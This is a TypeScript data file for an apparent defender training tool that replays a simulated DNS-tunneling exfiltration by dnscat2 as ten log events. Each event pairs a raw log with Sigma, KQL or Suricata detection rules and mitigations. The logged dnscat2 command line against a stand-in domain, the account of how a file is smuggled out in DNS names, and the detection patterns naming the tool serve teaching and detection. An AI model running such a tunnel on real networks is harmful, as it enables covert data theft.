import type { TelemetryEvent } from '../types';
import { BLOCKED_NAME, COMMAND_ANSWER, DATA_NAME, HELLO_ANSWER, HELLO_NAME, IDLE_NAME } from './samples';

const zeek = (ts: string, uid: string, port: number, id: number, rtt: number, query: string, answer: string) =>
  `{"ts":${ts},"uid":"${uid}","id.orig_h":"10.10.44.14","id.orig_p":${port},"id.resp_h":"10.10.2.53","id.resp_p":53,"proto":"udp","trans_id":${id},"rtt":${rtt},"query":"${query}","qclass":1,"qclass_name":"C_INTERNET","qtype":16,"qtype_name":"TXT","rcode":0,"rcode_name":"NOERROR","AA":false,"TC":false,"RD":true,"RA":true,"Z":0,"answers":["TXT ${answer.length} ${answer}"],"TTLs":[60.0],"rejected":false}`;

export const DNS_TUNNELING_TELEMETRY: TelemetryEvent[] = [
  {
    id: 'dns-ev-1',
    no: 1,
    stageIndex: 1,
    timestamp: '00:00.000',
    sourceNodeId: 'workstation',
    targetNodeId: 'client_proc',
    sourceLabel: 'WKSTN-FIN-14 (10.10.44.14)',
    targetLabel: 'dnscat2.exe, PID 6120',
    sourceType: 'SYSMON',
    protocolOrEventId: 'Sysmon event 1',
    shortAction: 'TUNNEL CLIENT STARTS',
    info: 'dnscat2.exe starts in the account of j.meyer. Its command line names the domain cdn-status.example and the record type TXT',
    sizeOrCode: 'PID 6120',
    severity: 'HIGH',
    mitreId: 'T1132.001',
    explanation:
      'Event 1 records each new process with its command line. A renamed file would hide the program name, but the option --dns domain= would remain in the command line. How the file reached the workstation is not part of this scenario.',
    rawLog: `Process Create:
UtcTime: 2026-11-10 09:14:02.004
ProcessId: 6120
Image: C:\\Users\\j.meyer\\AppData\\Local\\Temp\\dnscat2.exe
CommandLine: dnscat2.exe --dns domain=cdn-status.example,type=TXT
User: CORP\\j.meyer
IntegrityLevel: Medium
ParentProcessId: 4408
ParentImage: C:\\Windows\\explorer.exe`,
    detectionRule: {
      type: 'SIGMA',
      title: 'DNS tunnel client by name or option',
      ruleCode: `title: DNS tunnel client by name or option
logsource:
  category: process_creation
  product: windows
detection:
  name:
    Image|contains: '\\dnscat2'
  option:
    CommandLine|contains|all:
      - '--dns'
      - 'domain='
  condition: name or option
level: high`,
      mitigation:
        'Allow programs only from approved folders, so a file in a Temp folder cannot start. The public Sigma rule 98a96a5a-64a0-4c42-92c5-489da3866cb0 looks for the program name.',
    },
  },
  {
    id: 'dns-ev-2',
    no: 2,
    stageIndex: 1,
    timestamp: '00:00.412',
    sourceNodeId: 'client_proc',
    targetNodeId: 'resolver',
    sourceLabel: 'dnscat2.exe, PID 6120',
    targetLabel: 'DNS-INT-01 (10.10.2.53)',
    sourceType: 'NETWORK',
    protocolOrEventId: 'Zeek dns.log',
    shortAction: 'BYTES BECOME A NAME',
    info: 'The first question has a name of 167 characters. Three labels carry the 73 bytes of the first message as hexadecimal text',
    sizeOrCode: '167 characters',
    severity: 'HIGH',
    mitreId: 'T1132.001',
    explanation:
      'The labels have 60, 60 and 26 characters. Together they are 146 hexadecimal characters, which is 73 bytes. This first message contains the public key of the client, from which both sides later calculate their session keys.',
    rawLog: zeek('1794302042.412', 'CdT5sX1u8Kq0bLwR9f', 53412, 21044, 0.047, HELLO_NAME, HELLO_ANSWER),
    detectionRule: {
      type: 'SIGMA',
      title: 'DNS name with long hexadecimal labels',
      ruleCode: `title: DNS name with long hexadecimal labels
logsource:
  category: dns
detection:
  selection:
    query|re: '^([0-9a-f]{60}\\.)+[0-9a-f]{2,60}\\.'
  condition: selection
level: medium`,
      mitigation:
        'The pattern matches the hexadecimal form of dnscat2. Other tools use other alphabets, so combine it with a rule that counts names per domain.',
    },
  },
  {
    id: 'dns-ev-3',
    no: 3,
    stageIndex: 2,
    timestamp: '00:00.415',
    sourceNodeId: 'client_proc',
    targetNodeId: 'sensors',
    sourceLabel: 'dnscat2.exe, PID 6120',
    targetLabel: 'Sysmon on WKSTN-FIN-14',
    sourceType: 'SYSMON',
    protocolOrEventId: 'Sysmon event 3',
    shortAction: 'OWN PACKET TO PORT 53',
    info: 'Event 3 names dnscat2.exe as the process that sends UDP packets to 10.10.2.53, port 53. Event 22 has no entry for its names',
    sizeOrCode: 'UDP 53',
    severity: 'HIGH',
    mitreId: 'T1071.004',
    explanation:
      'On Windows, questions through the system functions are normally sent by svchost.exe with the service Dnscache. Another program that talks to port 53 itself is unusual. Event 3 is disabled by default and must be switched on in the Sysmon configuration.',
    rawLog: `Network connection detected:
UtcTime: 2026-11-10 09:14:02.415
ProcessId: 6120
Image: C:\\Users\\j.meyer\\AppData\\Local\\Temp\\dnscat2.exe
User: CORP\\j.meyer
Protocol: udp
Initiated: true
SourceIp: 10.10.44.14
SourcePort: 53412
DestinationIp: 10.10.2.53
DestinationPort: 53
DestinationPortName: domain`,
    detectionRule: {
      type: 'SIGMA',
      title: 'Program other than the DNS service talks to port 53',
      ruleCode: `title: Program other than the DNS service talks to port 53
logsource:
  category: network_connection
  product: windows
detection:
  selection:
    DestinationPort: 53
    Initiated: 'true'
  filter:
    Image|endswith: '\\svchost.exe'
  condition: selection and not filter
level: medium`,
      mitigation:
        'Browsers and administration tools such as nslookup.exe also do this. Keep a short list of the ones you expect and examine the rest.',
    },
  },
  {
    id: 'dns-ev-4',
    no: 4,
    stageIndex: 2,
    timestamp: '00:01.120',
    sourceNodeId: 'workstation',
    targetNodeId: 'resolver',
    sourceLabel: 'OUTLOOK.EXE on WKSTN-FIN-14',
    targetLabel: 'DNS-INT-01 (10.10.2.53)',
    sourceType: 'SYSMON',
    protocolOrEventId: 'Sysmon event 22',
    shortAction: 'NORMAL QUESTION',
    info: 'OUTLOOK.EXE asks for mail.corp.example through Windows. Event 22 records the name, the answer and the process',
    sizeOrCode: 'Status 0',
    severity: 'INFO',
    mitreId: 'T1071.004',
    explanation:
      'This is the comparison. Event 22 works for programs that use the Windows function family DnsQuery. The absence of an entry therefore does not prove that a program asked nothing.',
    rawLog: `Dns query:
UtcTime: 2026-11-10 09:14:03.120
ProcessId: 7764
QueryName: mail.corp.example
QueryStatus: 0
QueryResults: ::ffff:10.10.2.80;
Image: C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE
User: CORP\\j.meyer`,
    detectionRule: {
      type: 'KQL',
      title: 'Names that the network saw and event 22 did not',
      ruleCode: `// ZeekDns and SysmonDns are example names for your own tables.
ZeekDns
| where TimeGenerated > ago(1h) and SrcIp == "10.10.44.14"
| distinct Query
| join kind=leftanti (
    SysmonDns
    | where TimeGenerated > ago(1h) and Computer == "WKSTN-FIN-14"
    | distinct QueryName
  ) on $left.Query == $right.QueryName`,
      mitigation:
        'Compare both logs for a suspicious computer. Names that exist only in the network log come from a program with its own DNS code.',
    },
  },
  {
    id: 'dns-ev-5',
    no: 5,
    stageIndex: 3,
    timestamp: '00:01.562',
    sourceNodeId: 'resolver',
    targetNodeId: 'attacker_ns',
    sourceLabel: 'DNS-INT-01 (10.10.2.53)',
    targetLabel: 'Name server 198.51.100.77',
    sourceType: 'NETWORK',
    protocolOrEventId: 'Zeek conn.log at the internet link',
    shortAction: 'RESOLVER CARRIES IT OUT',
    info: 'DNS-INT-01 passes the question on to 198.51.100.77. At the internet link the source is the resolver, not the workstation',
    sizeOrCode: 'UDP 53',
    severity: 'MEDIUM',
    mitreId: 'T1071.004',
    explanation:
      'Each name is new, so the resolver has no stored answer and must ask outside. A sensor that listens only at the internet link sees the resolver as source. To find the workstation, a sensor in front of the resolver or the query log of the resolver is needed.',
    rawLog: `{"ts":1794302043.562,"uid":"CkP2vQ4mZt7Yh1sNe3","id.orig_h":"10.10.2.53","id.orig_p":41877,"id.resp_h":"198.51.100.77","id.resp_p":53,"proto":"udp","service":"dns","duration":0.041,"orig_bytes":71,"resp_bytes":118,"conn_state":"SF"}`,
    detectionRule: {
      type: 'KQL',
      title: 'Rarely used external name server with much traffic',
      ruleCode: `// ZeekConn is an example name for your own table.
ZeekConn
| where TimeGenerated > ago(1d) and SrcIp == "10.10.2.53" and DstPort == 53
| summarize Questions = count(), Bytes = sum(OrigBytes) by DstIp
| where Questions > 200
| order by Bytes desc`,
      mitigation: 'Compare the list with the previous weeks. A new address with many questions deserves a look at the names that were asked.',
    },
  },
  {
    id: 'dns-ev-6',
    no: 6,
    stageIndex: 3,
    timestamp: '17:05.210',
    sourceNodeId: 'attacker_ns',
    targetNodeId: 'resolver',
    sourceLabel: 'Name server 198.51.100.77',
    targetLabel: 'DNS-INT-01, on to dnscat2.exe',
    sourceType: 'NETWORK',
    protocolOrEventId: 'Zeek dns.log',
    shortAction: 'TXT BRINGS A COMMAND',
    info: 'The answer to a short idle question contains 104 hexadecimal characters. They are the encrypted command DOWNLOAD with a file path',
    sizeOrCode: 'TXT 104',
    severity: 'CRITICAL',
    mitreId: 'T1071.004',
    explanation:
      'Usual idle answers of this session have 34 characters. The longer one carries 35 bytes of a command: length, number, type and the path C:\\Finance\\payments-q4.csv. In the log only the length is visible, because the content is encrypted.',
    rawLog: zeek('1794303067.210', 'CdT5sX1u8Kq0bLwR9f', 53412, 28120, 0.048, IDLE_NAME, COMMAND_ANSWER),
    detectionRule: {
      type: 'SIGMA',
      title: 'TXT answer with long hexadecimal text',
      ruleCode: `title: TXT answer with long hexadecimal text
logsource:
  product: zeek
  service: dns
detection:
  selection:
    qtype_name: TXT
    answers|re: 'TXT [0-9]+ [0-9a-f]{64,}'
  condition: selection
level: medium`,
      mitigation:
        'TXT records also carry mail settings such as SPF and DKIM. Those questions come from mail servers and not from a workstation in the finance department.',
    },
  },
  {
    id: 'dns-ev-7',
    no: 7,
    stageIndex: 3,
    timestamp: '17:05.260',
    sourceNodeId: 'client_proc',
    targetNodeId: 'resolver',
    sourceLabel: 'dnscat2.exe, PID 6120',
    targetLabel: 'DNS-INT-01 (10.10.2.53)',
    sourceType: 'NETWORK',
    protocolOrEventId: 'Zeek dns.log',
    shortAction: 'FILE LEAVES IN NAMES',
    info: 'One of 500 questions. Its name has 228 characters and carries 86 bytes of the answer to the command',
    sizeOrCode: '228 characters',
    severity: 'CRITICAL',
    mitreId: 'T1041',
    explanation:
      'The file has 42,992 bytes. With 8 bytes of command header that makes 43,000 bytes, or 500 questions of 86 bytes. The client sends the next one as soon as an answer arrives, so at 48 milliseconds per round trip the transfer takes about 24 seconds.',
    rawLog: zeek('1794303067.260', 'CdT5sX1u8Kq0bLwR9f', 53412, 5917, 0.048, DATA_NAME, '9b47017c1e0c55b1e7d29403d2a8f3419c'),
    detectionRule: {
      type: 'SURICATA',
      title: 'Many very long DNS names from one computer',
      ruleCode: `alert dns $HOME_NET any -> any 53 (msg:"LOCAL many long DNS names from one host"; dns.query; bsize:>150; threshold:type both, track by_src, count 20, seconds 60; classtype:bad-unknown; sid:1000711; rev:1;)`,
      mitigation: 'Names of more than 150 characters are rare. The threshold reports a computer only when at least 20 of them appear within a minute.',
    },
  },
  {
    id: 'dns-ev-8',
    no: 8,
    stageIndex: 3,
    timestamp: '31:00.000',
    sourceNodeId: 'resolver',
    targetNodeId: 'sensors',
    sourceLabel: 'DNS-INT-01, questions of 15 minutes',
    targetLabel: 'SIEM rule',
    sourceType: 'IDS_ALERT',
    protocolOrEventId: 'Counted from Zeek dns.log',
    shortAction: 'COUNT PER DOMAIN',
    info: 'The rule reports a computer above 200 names in 15 minutes. WKSTN-FIN-14 asked for 1336 different names below cdn-status.example',
    sizeOrCode: '1336 names',
    severity: 'HIGH',
    mitreId: 'T1041',
    explanation:
      'No single name proves a tunnel. The combination does: many different names below one domain, long names, one record type and one computer. Content delivery networks and reputation lookups of security products also create many unusual names, so the rule needs a list of known exceptions.',
    rawLog: `rule=dns-unique-names window=2026-11-10T09:30:00Z/2026-11-10T09:45:00Z src=10.10.44.14 domain=cdn-status.example unique_names=1336 names_over_150_chars=500 qtype=TXT`,
    detectionRule: {
      type: 'KQL',
      title: 'Many different names below one domain',
      ruleCode: `// ZeekDns is an example name for your own table.
ZeekDns
| extend Labels = split(Query, ".")
| extend Domain = strcat(Labels[-2], ".", Labels[-1])
| summarize Names = dcount(Query), MeanLength = avg(strlen(Query)), Types = make_set(QtypeName)
    by SrcIp, Domain, bin(TimeGenerated, 15m)
| where Names > 200 and MeanLength > 50`,
      mitigation:
        'Exclude known delivery networks by name and look at every new exception. For domains such as co.uk the last two labels are not enough, so use a public suffix list there.',
    },
  },
  {
    id: 'dns-ev-9',
    no: 9,
    stageIndex: 4,
    timestamp: '72:38.118',
    sourceNodeId: 'resolver',
    targetNodeId: 'client_proc',
    sourceLabel: 'DNS-INT-01 (policy zone)',
    targetLabel: 'dnscat2.exe, PID 6120',
    sourceType: 'SERVER_LOG',
    protocolOrEventId: 'BIND log, category rpz',
    shortAction: 'NAME REFUSED',
    info: 'The policy zone matches *.cdn-status.example. The client receives NXDOMAIN, and the question does not leave the company',
    sizeOrCode: 'NXDOMAIN',
    severity: 'INFO',
    mitreId: 'T1071.004',
    explanation:
      'By default BIND first asks outside and applies the policy afterwards. The data in the name would then still leave. With qname-wait-recurse no the rule for the name is applied before any question goes out.',
    rawLog: `10-Nov-2026 10:26:40.118 rpz: info: client @0x7f2c58014c68 10.10.44.14#53412 (${BLOCKED_NAME}): rpz QNAME NXDOMAIN rewrite ${BLOCKED_NAME}/TXT/IN via ${BLOCKED_NAME}.rpz.corp.example`,
    detectionRule: {
      type: 'SIGMA',
      title: 'Computer asks for a blocked name',
      ruleCode: `title: Computer asks for a blocked name
logsource:
  product: bind
  service: rpz
detection:
  keywords:
    - 'NXDOMAIN rewrite'
  condition: keywords
level: high`,
      mitigation: 'Every hit names a computer on which a tunnel client may still be running. Examine it, because the policy zone stops the names and not the program.',
    },
  },
  {
    id: 'dns-ev-10',
    no: 10,
    stageIndex: 4,
    timestamp: '87:12.000',
    sourceNodeId: 'workstation',
    targetNodeId: 'edge_fw',
    sourceLabel: 'WKSTN-FIN-14 (test of the responders)',
    targetLabel: 'FW-EDGE-01',
    sourceType: 'SERVER_LOG',
    protocolOrEventId: 'Firewall log',
    shortAction: 'DIRECT WAY CLOSED',
    info: 'The responders ask 198.51.100.77 directly as a test. FW-EDGE-01 drops the packet, because only DNS-INT-01 may use port 53',
    sizeOrCode: 'UDP 53',
    severity: 'INFO',
    mitreId: 'T1071.004',
    explanation:
      'dnscat2 has an option for direct questions to its own server. Until this rule was set, direct questions on port 53 could pass the firewall, so the client could have gone around the resolver and its policy zone. Port 853 is closed as well, and browsers get a policy against DNS over HTTPS.',
    rawLog: `Nov 10 10:41:14 FW-EDGE-01 kernel: DNS-DENY IN=lan0 OUT=wan0 SRC=10.10.44.14 DST=198.51.100.77 LEN=64 TOS=0x00 PREC=0x00 TTL=127 ID=51208 PROTO=UDP SPT=58821 DPT=53 LEN=44`,
    detectionRule: {
      type: 'SURICATA',
      title: 'DNS that does not go to the company resolver',
      ruleCode: `alert udp [$HOME_NET,!10.10.2.53] any -> $EXTERNAL_NET 53 (msg:"LOCAL DNS to external server from client"; threshold:type limit, track by_src, count 1, seconds 300; classtype:policy-violation; sid:1000712; rev:1;)`,
      mitigation: 'Drop port 53 and port 853 to the internet for every computer except the company resolvers, over UDP and TCP and for IPv4 and IPv6.',
    },
  },
];
